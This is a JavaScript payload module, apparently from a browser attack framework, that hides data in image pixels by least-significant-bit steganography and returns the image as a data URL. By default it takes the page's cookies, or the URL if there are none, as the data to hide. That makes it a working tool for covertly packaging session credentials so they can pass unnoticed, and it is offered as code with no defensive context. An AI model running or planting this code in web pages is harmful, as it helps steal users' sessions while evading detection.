// Hide data in image pixels using LSB steganography
(async function(args, report) {
  function _el(t) { try { return document.createElementNS('http://www.w3.org/1999/xhtml', t); } catch(e) { return document.createElement(t); } }

  var data = (args && args.data) || (document.cookie || 'url=' + window.location.href);
  var imageUrl = (args && args.image_url) || '';
  var bitsPerChannel = (args && args.bits) || 1;
  var outputFormat = (args && args.format) || 'png';

  if (bitsPerChannel < 1) bitsPerChannel = 1;
  if (bitsPerChannel > 4) bitsPerChannel = 4;

  function textToBytes(str) {
    var bytes = [];
    var encoded = encodeURIComponent(str);
    for (var i = 0; i < encoded.length; i++) {
      if (encoded[i] === '%') {
        bytes.push(parseInt(encoded.substring(i + 1, i + 3), 16));
        i += 2;
      } else {
        bytes.push(encoded.charCodeAt(i));
      }
    }
    return bytes;
  }

  function bytesToBits(bytes, bpc) {
    var bits = [];
    var mask = (1 << bpc) - 1;
    for (var i = 0; i < bytes.length; i++) {
      for (var shift = 8 - bpc; shift >= 0; shift -= bpc) {
        bits.push((bytes[i] >> shift) & mask);
      }
      if (8 % bpc !== 0) {
        var remaining = 8 % bpc;
        bits.push((bytes[i] & ((1 << remaining) - 1)) << (bpc - remaining));
      }
    }
    return bits;
  }

  var dataBytes = textToBytes(data);

  var lengthBytes = [
    (dataBytes.length >> 24) & 0xFF,
    (dataBytes.length >> 16) & 0xFF,
    (dataBytes.length >> 8) & 0xFF,
    dataBytes.length & 0xFF
  ];

  var allBytes = lengthBytes.concat(dataBytes);
  var dataBits = bytesToBits(allBytes, bitsPerChannel);

  var canvas = _el('canvas');
  var ctx = canvas.getContext('2d');

  var img;

  if (imageUrl) {
    img = await new Promise(function(resolve, reject) {
      var image = new Image();
      image.crossOrigin = 'anonymous';
      image.onload = function() { resolve(image); };
      image.onerror = function() { reject(new Error('Failed to load cover image')); };
      image.src = imageUrl;
    });
    canvas.width = img.width;
    canvas.height = img.height;
    ctx.drawImage(img, 0, 0);
  } else {
    var neededPixels = Math.ceil(dataBits.length / 3);
    var dim = Math.max(Math.ceil(Math.sqrt(neededPixels)), 64);
    canvas.width = dim;
    canvas.height = dim;

    for (var y = 0; y < dim; y++) {
      for (var x = 0; x < dim; x++) {
        var r = Math.floor(Math.random() * 256);
        var g = Math.floor(Math.random() * 256);
        var b = Math.floor(Math.random() * 256);
        ctx.fillStyle = 'rgb(' + r + ',' + g + ',' + b + ')';
        ctx.fillRect(x, y, 1, 1);
      }
    }
  }

  var imageData = ctx.getImageData(0, 0, canvas.width, canvas.height);
  var pixels = imageData.data;

  var availableChannels = (pixels.length / 4) * 3;
  if (dataBits.length > availableChannels) {
    return {
      success: false,
      error: 'Data too large for cover image',
      data_bits: dataBits.length,
      available_channels: availableChannels,
      max_bytes: Math.floor(availableChannels / (8 / bitsPerChannel)) - 4,
      timestamp: Date.now()
    };
  }

  var clearMask = ~((1 << bitsPerChannel) - 1) & 0xFF;
  var bitIndex = 0;
  var pixelIndex = 0;

  while (bitIndex < dataBits.length && pixelIndex < pixels.length) {
    var channelOffset = pixelIndex % 4;

    if (channelOffset === 3) {
      pixelIndex++;
      continue;
    }

    pixels[pixelIndex] = (pixels[pixelIndex] & clearMask) | dataBits[bitIndex];
    bitIndex++;
    pixelIndex++;
  }

  ctx.putImageData(imageData, 0, 0);

  var mimeType = outputFormat === 'bmp' ? 'image/bmp' : 'image/png';
  var dataUrl = canvas.toDataURL(mimeType);

  return {
    success: true,
    stego_image: dataUrl,
    data_length: data.length,
    encoded_bytes: dataBytes.length,
    bits_used: dataBits.length,
    image_dimensions: { width: canvas.width, height: canvas.height },
    bits_per_channel: bitsPerChannel,
    capacity_used: ((dataBits.length / availableChannels) * 100).toFixed(2) + '%',
    timestamp: Date.now()
  };
})
